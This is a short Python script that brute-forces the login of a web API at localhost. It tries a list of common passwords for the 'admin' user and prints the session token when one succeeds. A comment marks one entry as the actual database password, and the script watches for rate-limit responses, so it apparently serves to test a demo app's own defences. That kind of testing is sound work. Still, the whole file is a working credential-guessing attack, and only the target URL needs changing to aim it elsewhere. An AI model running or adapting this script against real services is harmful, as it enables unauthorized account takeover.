import requests
import time
import sys

# Configuration
TARGET_URL = "http://localhost:5000/api/login"
USERNAME = "admin"
# A small dictionary of common passwords
PASSWORDS = [
    "123456",
    "password",
    "admin",
    "qwerty",
    "letmein",
    "welcome",
    "backdoor123", 
    "admin123", # The actual DB password
    "secret",
    "supersecret"
]

def brute_force():
    print(f"[*] Starting brute force attack against {TARGET_URL}")
    print(f"[*] Target User: {USERNAME}")
    print(f"[*] Testing {len(PASSWORDS)} passwords...")
    
    start_time = time.time()
    
    for i, password in enumerate(PASSWORDS):
        # print(f"[-] Trying: {password}") # Uncomment to see every attempt
        
        try:
            response = requests.post(TARGET_URL, json={
                "username": USERNAME,
                "password": password
            })
            
            # Check for success (HTTP 200 and a token)
            if response.status_code == 200 and 'token' in response.json():
                end_time = time.time()
                print(f"\n[+] SUCCESS! Password found: '{password}'")
                print(f"[+] Time taken: {end_time - start_time:.2f} seconds")
                print(f"[+] Token: {response.json()['token']}")
                return
            
            # Optional: Check for rate limiting (HTTP 429)
            if response.status_code == 429:
                print(f"\n[!] RATE LIMITED at attempt {i+1}!")
                return

        except requests.exceptions.ConnectionError:
            print("\n[!] Connection Error: Is the server running?")
            return
        except Exception as e:
            print(f"\n[!] Error: {e}")
            
    print("\n[-] Attack finished. Password not found in list.")

if __name__ == "__main__":
    brute_force()
